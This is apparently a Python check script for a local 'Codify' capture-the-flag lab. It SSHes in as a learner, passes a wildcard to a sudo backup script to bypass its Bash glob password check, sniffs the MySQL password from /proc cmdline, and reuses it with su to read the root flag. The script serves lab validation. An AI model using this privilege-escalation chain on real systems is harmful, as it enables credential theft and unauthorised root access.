#!/usr/bin/env python3
"""Validate Codify's sudo backup, process-password argument and root reuse path."""
from __future__ import annotations

import json
import os
from pathlib import Path

import paramiko

ROOT = Path(__file__).resolve().parents[3]
LAB = ROOT / "labs/codify"
VERSION = "1.0.0"
credentials = json.loads((LAB / "credentials" / "releases" / f"{VERSION}.json").read_text())
manifest = json.loads((LAB / "flags" / "releases" / f"{VERSION}.json").read_text())
JOSHUA_PASSWORD = credentials["joshua_password"]
ROOT_PASSWORD = credentials["root_password"]
ROOT_FLAG = manifest["flags"]["root"]
SSH_PORT = int(os.environ.get("CODIFY_SSH_PORT", "10022"))


def require(condition: bool, message: str) -> None:
    if not condition:
        raise AssertionError(message)


def main() -> None:
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        "127.0.0.1",
        port=SSH_PORT,
        username="joshua",
        password=JOSHUA_PASSWORD,
        timeout=12,
        auth_timeout=12,
        banner_timeout=12,
        allow_agent=False,
        look_for_keys=False,
    )
    try:
        _stdin, stdout, stderr = client.exec_command(
            "test -x /usr/bin/mysql && test -x /usr/bin/mysqldump && "
            "test -r /proc/self/cmdline && id -un",
            timeout=12,
        )
        preflight = stdout.read().decode("utf-8", "replace").strip()
        preflight_err = stderr.read().decode("utf-8", "replace")
        preflight_status = stdout.channel.recv_exit_status()
        require(preflight_status == 0 and preflight == "joshua",
                "backup client or learner process-inspection preflight failed: " + preflight_err)
        print("PASS: learner account and original MySQL client command paths are present.", flush=True)

        stdin, stdout, stderr = client.exec_command(
            "sudo -S -p '' -l", get_pty=True, timeout=15
        )
        stdin.write(JOSHUA_PASSWORD + "\n")
        stdin.flush()
        try:
            stdin.channel.shutdown_write()
        except Exception:
            pass
        listing = stdout.read().decode("utf-8", "replace")
        listing_err = stderr.read().decode("utf-8", "replace")
        status = stdout.channel.recv_exit_status()
        require(status == 0 and "/opt/scripts/mysql-backup.sh" in listing,
                "the original backup utility is not authorized by sudo: " + listing_err)
        print("PASS: joshua is authorized to run only the intended backup utility.", flush=True)

        remote = r"""set +e
observed=0
for attempt in $(seq 1 8); do
  marker=$(mktemp /tmp/codify-proc.XXXXXX)
  (
    mysql_path="/usr/bin/mysql"
    dump_path="/usr/bin/mysqldump"
    maria_path="/usr/bin/mariadb"
    maria_dump_path="/usr/bin/mariadb-dump"
    for i in $(seq 1 20000); do
      for f in /proc/[0-9]*/cmdline; do
        [ -r "$f" ] || continue
        is_client=0
        has_password=0
        while IFS= read -r -d '' arg || [ -n "$arg" ]; do
          case "$arg" in
            "$mysql_path"|"$dump_path"|"$maria_path"|"$maria_dump_path") is_client=1 ;;
          esac
          case "$arg" in
            -p|-p?*|--password|--password=*) has_password=1 ;;
          esac
        done < "$f"
        if [[ "$is_client" -eq 1 && "$has_password" -eq 1 ]]; then
          : > "$marker"
          exit 0
        fi
      done
      sleep 0.001
    done
    exit 1
  ) &
  monitor_pid=$!
  sudo -k
  printf '%s\n%s\n' 'JOSHUA_PASSWORD_VALUE' '*' | sudo -S -p '' /opt/scripts/mysql-backup.sh
  backup_status=$?
  wait "$monitor_pid"
  monitor_status=$?
  if [[ "$backup_status" -ne 0 ]]; then
    rm -f "$marker"
    exit "$backup_status"
  fi
  if [[ "$monitor_status" -eq 0 && -s "$marker" ]]; then
    observed=1
    rm -f "$marker"
    break
  fi
  rm -f "$marker"
done
printf 'PROCESS_PASSWORD_ARGUMENT_PRESENT=%s\n' "$observed"
exit 0
""".replace("JOSHUA_PASSWORD_VALUE", JOSHUA_PASSWORD)

        _stdin, stdout, stderr = client.exec_command(remote, timeout=180)
        output = stdout.read().decode("utf-8", "replace")
        error = stderr.read().decode("utf-8", "replace")
        status = stdout.channel.recv_exit_status()
        require(status == 0, "backup command failed: " + output[-2000:] + error[-2000:])
        require("Password confirmed!" in output, "Bash glob comparison did not accept wildcard input")
        require("Backing up database: codify" in output, "the real codify database was not backed up")
        require("PROCESS_PASSWORD_ARGUMENT_PRESENT=1" in output,
                "the unprivileged process monitor did not observe a MySQL client password option")
        print("PASS: the Bash glob comparison accepts wildcard input.", flush=True)
        print("PASS: an unprivileged process monitor observes the real backup client's password option.", flush=True)

        root_command = "printf '%s\\n' '" + ROOT_PASSWORD + "' | su - root -c 'cat /root/root.txt'"
        _stdin, stdout, stderr = client.exec_command(root_command, timeout=20)
        root_output = stdout.read().decode("utf-8", "replace")
        root_error = stderr.read().decode("utf-8", "replace")
        root_status = stdout.channel.recv_exit_status()
        require(root_status == 0 and ROOT_FLAG in root_output,
                "credential reuse did not return the exact Root Flag: " + root_output[-1000:] + root_error[-1000:])
        print("PASS: recovered database credential authenticates local root and returns Root Flag.", flush=True)
    finally:
        client.close()


if __name__ == "__main__":
    main()
